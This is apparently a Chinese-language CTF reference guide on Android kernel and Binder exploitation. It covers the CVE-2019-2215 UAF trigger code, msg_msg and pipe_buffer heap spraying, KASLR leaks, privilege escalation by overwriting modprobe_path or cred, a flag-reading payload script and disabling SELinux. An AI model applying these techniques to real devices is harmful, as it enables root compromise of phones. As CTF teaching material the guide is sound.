---
title: CTF Pwn - Android 内核与 Binder 漏洞利用
categories:
  - pwn
  - mobile
topics:
  - Android kernel
  - binder
  - CVE-2019-2215
  - msg_msg
  - pipe_buffer
  - modprobe_path
  - SELinux
signals:
  - boot.img
  - vmlinux
  - 内核模块 ioctl
  - binder
  - adb push
  - KASAN
load_when: 题目给出 Android boot.img、vmlinux 或内核模块，需要通过 UAF/越界读写拿到 root 或读取 /data 下的 flag。
---

# CTF Pwn - Android 内核与 Binder 漏洞利用

> **适用版本**: Android 内核 4.4 – 6.6（goldfish/ranchu、Pixel 常见）
> **最后更新**: 2026-11-29
> **覆盖**: boot.img 解包、内核模块题、Binder UAF（CVE-2019-2215）、msg_msg/pipe_buffer 堆喷、KASLR 泄露、modprobe_path 提权、SELinux 处理
> **参考**: Project Zero Bad Binder、Android 安全公告、D3CTF d3kheap 分析

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 附件含 `boot.img`、`vmlinux`、`system.img`、`vendor.img`，或一个 `.ko` + 启动脚本。
- 题目描述提到 “Android 内核”“Binder”“goldfish”“adb”，或给了 `run.sh` 启动 QEMU/emulator。
- 目标是在 `/data/local/tmp` 下执行 exp，读取 `/data/flag` 或拿到 root shell。

### 5 分钟检查清单

```bash
# 1. 解 boot.img
unpack_bootimg --boot_img boot.img --out boot_out
file boot_out/kernel            # Image / Image.gz / Image.lz4
extract-vmlinux boot_out/kernel > vmlinux

# 2. 看内核版本与配置
strings vmlinux | grep -m1 "Linux version"
# 有 /proc/config.gz 时：zcat /proc/config.gz | grep -E "KASLR|CFI|KASAN|SLAB_FREELIST"

# 3. 看模块与设备
modinfo ./vuln.ko
strings ./vuln.ko | grep -E "/dev/|ioctl|proc"

# 4. 看启动参数
cat run.sh | grep -E "qemu|-append|console"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 题目提供 `vuln.ko` + `insmod` | 直接打模块的 ioctl/read/write |
| 只有 `boot.img`，无模块 | 复现已知 CVE（binder、ashmem、n_tty 等） |
| 有 KASAN 输出 | 调试环境，先定位 UAF 对象大小 |
| `/proc/kallsyms` 全 0 | KASLR 开启，需要泄露 |
| SELinux enforcing | 提权后还要处理 SELinux 才能读 flag |

## 核心知识点

### 1. Android 内核题的环境

典型启动方式（QEMU/emulator）：

```bash
qemu-system-aarch64 \
  -M virt -cpu cortex-a57 -m 2G -nographic \
  -kernel arch/arm64/boot/Image \
  -append "console=ttyAMA0 root=/dev/vda rw" \
  -drive file=rootfs.img,format=raw,if=virtio \
  -s          # gdb 监听 1234
```

进入系统后通常以非 root 用户运行 exp：

```bash
adb push exp /data/local/tmp/exp
adb shell "cd /data/local/tmp && ./exp"
```

### 2. 内核模块题的通用结构

```c
static long vuln_ioctl(struct file *f, unsigned int cmd, unsigned long arg) {
    struct request req;
    if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
        return -EFAULT;
    switch (cmd) {
    case ALLOC:  return alloc_obj(req.size);
    case FREE:   return free_obj(req.idx);
    case EDIT:   return edit_obj(req.idx, req.data, req.size);  // 常见漏洞点
    case SHOW:   return show_obj(req.idx, req.data, req.size);
    }
    return -EINVAL;
}
```

高频漏洞：`copy_from_user` 长度未校验、`kmalloc` 后用 `kfree` 未置空、引用计数错误、`ioctl` 的 `arg` 直接当指针用。

### 3. Binder 与 Bad Binder（CVE-2019-2215）

漏洞：`binder_thread` 的等待队列 `wait_queue_head` 在 `BINDER_THREAD_EXIT` 后仍被 `epoll` 引用，造成 UAF。触发序列（简化）：

```c
int fd = open("/dev/binder", O_RDONLY);
struct epoll_event ev = { .events = EPOLLIN };
int epfd = epoll_create(1);
epoll_ctl(epfd, EPOLL_CTL_ADD, fd, &ev);   // binder 文件进入 epoll 等待队列
ioctl(fd, BINDER_THREAD_EXIT, 0);          // 释放 binder_thread，队列项悬空
// 之后通过堆喷复用该对象，再触发 epoll 回调
```

利用要点：

- UAF 对象大小约 0x100+，常用 `msg_msg`、`pipe_buffer`、`setxattr` 堆喷。
- 先用 `add_key`/`msg_msg` 泄露内核指针，再改 `cred` 或 `modprobe_path`。
- Project Zero 的在野利用链用 `iovec` 做读写，再提权。

CTF 中若只给内核镜像，先确认是否有 `CONFIG_ANDROID_BINDER_IPC=y` 和可访问的 `/dev/binder`。

### 4. msg_msg 与 pipe_buffer 堆喷

`msg_msg`（`msgsnd`/`msgrcv`）可分配 0x30 – 0x1000 的块，头部含 `m_list`、`m_type`、`m_ts`、`next`，是内核题最常用的“可控大小 + 可控内容 + 可读回”原语。

```c
struct msg_msg {
    struct list_head m_list;  // 0x00
    long m_type;              // 0x10
    size_t m_ts;              // 0x18
    struct msg_msgseg *next;  // 0x20
    void *security;           // 0x28
};                            // 数据从 0x30 开始
```

`pipe_buffer`（`pipe` 的 ring）字段含 `page`、`offset`、`len`、`ops`，改 `ops` 可劫持 `release` 回调；Dirty Pipe（CVE-2022-0847）则是 `flags` 未初始化导致可写只读文件页缓存。

### 5. KASLR 泄露

常见来源：

- `msg_msg` 的 `m_list.next/prev` 指向内核堆，泄露堆地址。
- `pipe_buffer->ops` 指向 `anon_pipe_buf_ops`，泄露内核基址。
- `seq_operations`（`/proc/self/stat` 打开后的对象）含函数指针。
- 内核日志/`dmesg`（若未限制）、`/sys/kernel/notes`、部分 ioctl 返回未初始化栈数据。

Android 上 `/proc/kallsyms` 通常对非 root 返回 0，别指望直接读符号。

### 6. 提权路径

| 目标 | 手法 |
| --- | --- |
| 改当前进程 cred | 找到 `task_struct`，把 `cred->uid/gid/euid` 置 0（需任意写 + 偏移） |
| `modprobe_path` | 覆盖为 `/data/local/tmp/x`，触发未知二进制执行 |
| `core_pattern` | 覆盖为 `|/data/local/tmp/x`，触发 core dump |
| `selinux_state` | 写 `enforcing=0`，或直接改 `cred->security` |
| `init_cred` | 把 `current->cred` 指向 `init_cred` |

Android 特有：即使 uid=0，SELinux 仍可能阻止读 `/data/flag`；需要 `setenforce 0` 或修改 `selinux_state.enforcing`。

### 7. 缓解措施

- **KASLR**：内核基址随机化，必须泄露。
- **CFI**：`CONFIG_CFI_CLANG` 对间接调用做类型检查，劫持函数指针要找合法签名。
- **SCS**：shadow call stack 保护返回地址，栈溢出打 ROP 变难。
- **MTE**：ARMv8.5+ 内存标签，UAF 直接触发 fault（部分机型）。
- **SLAB_FREELIST_HARDENED/RANDOM**：freelist 指针编码、随机化，堆喷要更精细。
- **HARDENED_USERCOPY**：`copy_to_user`/`copy_from_user` 越界检查。
- **SELinux + seccomp**：限制可利用面。

## 攻击链与解题流程

### Step 1：确定题目类型

- 模块题：先逆 `ioctl`，找 alloc/free/edit/show 的漏洞。
- CVE 题：确认内核版本与补丁状态，找对应 PoC。
- 逃逸题：从容器/应用沙箱逃到内核，再读 flag。

### Step 2：搭本地调试环境

```bash
# 启动带 gdb 的 QEMU
qemu-system-aarch64 -M virt -cpu cortex-a57 -m 2G -nographic \
  -kernel Image -append "console=ttyAMA0 root=/dev/vda rw nokaslr" \
  -drive file=rootfs.img,format=raw,if=virtio -s -S

# 另一个终端
gdb-multiarch vmlinux
(gdb) target remote :1234
(gdb) b vuln_ioctl
```

调试期加 `nokaslr`，最终 exp 必须处理 KASLR。

### Step 3：构造 UAF/越界原语

- 模块题：free 后不置空 → 用 `msg_msg` 占位 → 读回泄露 → 再改函数指针/cred。
- Binder 题：按 CVE-2019-2215 触发序列，先验证 UAF 能被 `msg_msg` 稳定复用。

### Step 4：泄露内核基址

```c
// 伪代码：读 pipe_buffer->ops 泄露内核基址
struct pipe_buffer *pb = (struct pipe_buffer *)leaked;
kernel_base = pb->ops - ANON_PIPE_BUF_OPS_OFFSET;
```

偏移从 `vmlinux` 用 `nm`/`objdump` 取，注意不同内核版本偏移不同。

### Step 5：写目标并提权

```bash
# modprobe_path 路线
echo -ne "/data/local/tmp/x\0" > /tmp/payload   # 通过任意写覆盖 modprobe_path
echo -ne "\xff\xff\xff\xff" > /tmp/trigger      # 触发未知二进制
chmod +x /tmp/x
/tmp/trigger
```

`/tmp/x` 内容：

```sh
#!/system/bin/sh
chmod 777 /data/flag
cat /data/flag > /data/local/tmp/out
```

### Step 6：处理 SELinux 与收尾

- 读 `/sys/fs/selinux/enforce`，若为 1，尝试写 0（需 root）。
- 仍被拒绝时，改 `cred->security` 或直接读内核内存中的 flag。
- 把 exp 静态编译（`aarch64-linux-android-gcc -static`），避免依赖设备 libc。

## 常见变体与绕过

- **无模块、只给 CVE**：先 `grep` 内核版本对应的安全公告，确认漏洞未修补。
- **KASAN 开启**：直接看报错定位对象大小与调用栈，快速确定喷什么。
- **CFI 挡住函数指针劫持**：改数据（cred、modprobe_path）而不是改代码指针。
- **MTE**：UAF 被硬件拦截，改打逻辑漏洞（越界写、类型混淆）。
- **SELinux 严格**：先提权到 root，再写 `selinux_state`，或直接读物理内存。
- **userfaultfd 被禁**：改用 `FUSE`、`msgsnd` 阻塞、`pipe` 填满做时序竞争。

## 工具与脚本模板

### boot.img 解包

```bash
unpack_bootimg --boot_img boot.img --out boot_out
# 老工具
abootimg -x boot.img
mkbootimg --unpack_bootimg --boot_img boot.img --out boot_out
```

### 交叉编译

```bash
export NDK=$HOME/android-ndk
$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang \
  -static -O2 -o exp exp.c
adb push exp /data/local/tmp/
```

### pwntools 通过 adb 交互

```python
from pwn import *
context.log_level = "debug"
io = process(["adb", "shell", "/data/local/tmp/exp"])
io.interactive()
```

### 常用 gdb 命令

```gdb
set architecture aarch64
target remote :1234
b *vuln_ioctl
x/20i $pc
p/x $x0
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 忘记 KASLR | 本地通、远程崩 | 泄露基址后再写 |
| 堆喷对象大小不匹配 | UAF 占位失败 | 用 KASAN/kmalloc 大小反推 |
| 模块符号偏移写死 | 换内核版本失效 | 从题给 `vmlinux` 取偏移 |
| SELinux 未处理 | uid=0 仍读不到 flag | 改 `selinux_state` 或 `cred->security` |
| exp 动态链接 | 设备上 `not found` | 静态编译 |
| 直接改 `modprobe_path` 但路径不可执行 | 触发无反应 | 确认文件系统 noexec、路径长度、权限 |

## 进阶方向

- `io_uring`、`nftables`、`netfilter` 等新攻击面。
- 内核 CFI 下的 JOP/COOP 链。
- MTE 绕过与硬件辅助漏洞利用。
- 从应用沙箱到内核的完整逃逸链（WebView → binder → 内核）。
- 结合 `seccomp` 的容器逃逸与命名空间利用。

## 参考来源

- [Project Zero: Bad Binder（CVE-2019-2215）](https://projectzero.google/2019/11/bad-binder-android-in-wild-exploit.html) — 访问于 2026-11-29
- [Android 安全公告 2019-10](https://source.android.com/docs/security/bulletin/2019-10-01) — 访问于 2026-11-29
- [利用 msg_msg 结构体进行提权](https://unrav31.github.io/2022/09/27/li-yong-msg-msg-jie-gou-ti-jin-xing-ti-quan/) — 访问于 2026-11-29
- [Dirty Pipe 漏洞分析](https://dirtypipe.cm4all.com/) — 访问于 2026-11-29
- [Linux 内核 self-protection 文档](https://docs.kernel.org/security/self-protection.html) — 访问于 2026-11-29
- [Android 内核概览](https://source.android.com/docs/core/architecture/kernel) — 访问于 2026-11-29
- [AOSP binder 文档](https://source.android.com/docs/core/architecture/hidl/binder-ipc) — 访问于 2026-11-29
- [syzkaller 内核 fuzzing](https://github.com/google/syzkaller) — 访问于 2026-11-29
